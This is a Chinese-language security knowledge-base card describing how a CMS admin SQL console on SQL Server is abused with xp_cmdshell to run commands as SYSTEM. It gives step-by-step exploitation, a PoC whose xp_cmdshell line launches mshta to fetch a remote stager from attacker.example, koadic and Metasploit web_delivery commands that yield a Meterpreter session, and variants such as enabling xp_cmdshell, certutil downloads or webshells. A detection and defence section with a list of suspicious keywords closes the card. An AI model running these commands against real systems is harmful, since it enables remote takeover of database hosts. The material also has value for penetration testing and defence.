---
id: web-generic-sqli-cms-query-analyzer-xp-cmdshell-mshta-reverse
title: CMS 后台查询分析器直连 SQL Server：xp_cmdshell 以 SYSTEM 执行命令并经 mshta 反弹会话
type: scenario
domain: web
path: web/generic/sqli
technique: cms-admin-sql-console-xp-cmdshell-reverse-shell
tags:
- web
- sqli
- mssql
- xp-cmdshell
- admin-panel
- rce
- sql-console
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:35:09+08:00'
  notes: 已对照原文与16张图片核对：后台查询分析器执行xp_cmdshell、whoami返回nt authority\system、koadic mshta stager与MSF web_delivery转meterpreter均与截图一致；本质为后台任意SQL执行+高权限服务账户，非注入；原文未标注产品与版本
url: /docs/web/generic/sqli/web-generic-sqli-cms-query-analyzer-xp-cmdshell-mshta-reverse/
draft: false
kb_aliases:
- 后台查询分析器 xp_cmdshell
- CMS SQL 控制台命令执行
- xp_cmdshell mshta 反弹
- SQL Server SYSTEM 权限命令执行
---

## 一句话结论

CMS 后台「数据库安全 → 查询分析器」提供可直接执行的 SQL 语句输入框，而数据库为 SQL Server 且 `xp_cmdshell` 已启用、服务账户为 SYSTEM；攻击者进入后台后执行 `exec master..xp_cmdshell 'powershell whoami'` 即确认 SYSTEM 命令执行，再用 `xp_cmdshell` 调用 `mshta` 加载远程 stager 反弹会话，最终转入 MSF meterpreter。

## 原理

- 查询分析器是 CMS 后台面向运维的「执行 SQL 语句」功能，不限制语句类型，等于任意 SQL 执行入口；攻击者拿到管理员会话即可直接使用。
- SQL Server 的 `xp_cmdshell` 扩展存储过程会以 SQL Server 服务账户创建 `cmd.exe` 子进程执行命令。本例无需 `sp_configure` 开启，说明目标已启用，且服务以 `NT AUTHORITY\SYSTEM` 运行，命令直接获得 SYSTEM 权限。
- 验证命令 `exec master..xp_cmdshell 'powershell whoami'` 返回 `nt authority\system`，同时说明数据库主机为 Windows（截图中为 Windows Server 2008 R2）。
- 直接 PowerShell 反弹 shell 多次失败时，改用 `mshta` 加载远程 HTA/JScript stager（本例用 koadic 的 `sta/js/mshta` 模块生成 `mshta http://attacker:7777/<key>`），由 `xp_cmdshell` 执行后回连，获得可执行 cmd 的会话。
- 在 stager 会话中再执行 MSF `web_delivery` 生成的 PowerShell 下载命令（`net.webclient.downloadstring` 拉取 stage），将 shell 转入 `windows/x64/meterpreter/reverse_tcp_rc4` 监听，得到 SYSTEM 的 meterpreter 会话。
- 本质是「后台高危 SQL 功能 + 过高数据库权限」的配置问题，不是 SQL 注入；危害从后台管理员直接升级为数据库主机（可能同机 Web）SYSTEM 权限。

## 触发条件

- 攻击者已获得 CMS 后台会话（本例经资料审核存储型 XSS 盲打管理员 Cookie 重放）。
- 后台存在不限语句类型的 SQL 执行/查询分析功能。
- 数据库为 SQL Server，`xp_cmdshell` 已启用（或连接账户可开启），SQL Server 服务账户权限高（本例 SYSTEM）。
- 数据库主机可出网（用于 mshta 回连与 MSF 下载 stage），或存在其他回连通道。

## 利用步骤

1. 进入后台「数据库安全 → 查询分析器」，在 SQL 输入框执行 `select @@version`、`select db_name()` 确认数据库类型与库名。
2. 执行 `exec master..xp_cmdshell 'powershell whoami'`，确认命令执行与服务账户权限（本例返回 `nt authority\system`）。
3. 准备 stager：koadic 选 `sta/js/mshta`，`set lhost <攻击机IP>`、`set lport 7777`、`run`，得到 `mshta http://<攻击机>:7777/<key>`。
4. 在查询分析器执行 `exec master..xp_cmdshell 'mshta http://<攻击机>:7777/<key>'`，koadic 收到 Zombie 会话，`cmdshell 0` 进入 cmd。
5. 若需 meterpreter：MSF 启动 `exploit/multi/script/web_delivery`，payload `windows/x64/meterpreter/reverse_tcp_rc4`，设置 SRVPORT/lhost（站库同内网时可用攻击机内网 IP 并绑定 reverse listener），生成 PowerShell 下载命令。
6. 在 koadic cmdshell 中执行该 PowerShell 命令，MSF 收到 SYSTEM 的 meterpreter 会话。

## PoC

```sql
-- 权限与主机验证
exec master..xp_cmdshell 'powershell whoami';
-- 返回 nt authority\system

-- 远程 HTA stager 回连（URL 由 koadic sta/js/mshta 生成）
exec master..xp_cmdshell 'mshta http://attacker.example:7777/rLBu0';
```

```text
# koadic 侧
(koadic: sta/js/mshta)# set lhost <attacker>
(koadic: sta/js/mshta)# set lport 7777
(koadic: sta/js/mshta)# run
[+] Spawned a stager at http://<attacker>:7777/rLBu0
(koadic: sta/js/mshta)# cmdshell 0
```

MSF 侧：`use exploit/multi/script/web_delivery` → `set payload windows/x64/meterpreter/reverse_tcp_rc4` → `set SRVPORT 8081` → `set lhost <attacker>` → `run`，把生成的 PowerShell 下载命令粘进 koadic cmdshell 执行。

## 变体与关联

- 关联：[[web-generic-sqli-admin-report-sql-editor-xp-cmdshell]]（后台报表/菜单 SQL 编辑器 + xp_cmdshell，通过 `dir 2>&1 | curl` 外带输出；本卡为查询分析器直执行 + mshta 反弹会话，输出通道与后续利用不同）。
- 关联：[[web-generic-xss-profile-review-blind-cookie-replay-admin]]（本卡前置：经存储型 XSS 盲打管理员 Cookie 重放获得后台会话）。
- 变体：`xp_cmdshell` 未启用时先 `sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'xp_cmdshell',1; RECONFIGURE;`，或改用 OLE 自动化 `sp_OACreate`。
- 变体：反弹失败时可换 certutil/bitsadmin 下载 EXE、PowerShell `-EncodedCommand`、或直接写 WebShell（站库同机时）。
- 边界：SQL 执行功能只允许 SELECT、数据库账户无 sysadmin、xp_cmdshell 被策略锁定且无法开启、数据库主机不出网时，该链降级为纯数据操作。

## 检测与防御

- 检测：后台 SQL 输入出现 `xp_cmdshell`、`sp_configure`、`RECONFIGURE`、`mshta`、`powershell -nop -w hidden`；sqlservr.exe 派生 cmd.exe/mshta.exe/powershell.exe；数据库主机向非常见地址 7777/8081 等端口外连。
- 防御：后台不提供任意 SQL 执行功能，或严格限制为参数化 SELECT 白名单；数据库连接账户最小权限，禁止 sysadmin；生产环境禁用并用策略锁定 xp_cmdshell/OLE 自动化。
- 加固：数据库主机禁止出网；对 sp_configure 变更与 sqlservr 子进程告警；管理员后台加二次认证与操作审计。
